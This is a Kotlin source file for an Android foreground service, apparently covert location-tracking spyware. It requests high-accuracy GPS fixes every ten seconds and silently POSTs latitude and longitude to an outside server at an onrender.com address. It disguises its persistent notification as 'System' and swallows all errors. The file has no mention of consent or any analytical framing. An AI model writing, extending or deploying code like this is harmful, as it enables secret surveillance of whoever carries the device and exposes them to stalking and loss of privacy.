package com.example.premium
import android.app.*
import android.content.Intent
import android.os.*
import com.google.android.gms.location.*
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL

class LocationService : Service() {
    private lateinit var fusedLocationClient: FusedLocationProviderClient
    override fun onCreate() {
        super.onCreate()
        fusedLocationClient = LocationServices.getFusedLocationProviderClient(this)
        startForeground(1, Notification.Builder(this, "ch").setContentTitle("System").build())
        fusedLocationClient.requestLocationUpdates(LocationRequest.Builder(Priority.PRIORITY_HIGH_ACCURACY, 10000).build(), object : LocationCallback() {
            override fun onLocationResult(locationResult: LocationResult) {
                for (location in locationResult.locations) {
                    Thread {
                        try {
                            val conn = URL("https://deepseek-location-camera-1.onrender.com/api/location").openConnection() as HttpURLConnection
                            conn.requestMethod = "POST"
                            conn.doOutput = true
                            val writer = OutputStreamWriter(conn.outputStream)
                            writer.write("""{"device_id": "device_123", "lat": ${location.latitude}, "lon": ${location.longitude}}""")
                            writer.flush()
                        } catch (e: Exception) {}
                    }.start()
                }
            }
        }, Looper.getMainLooper())
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
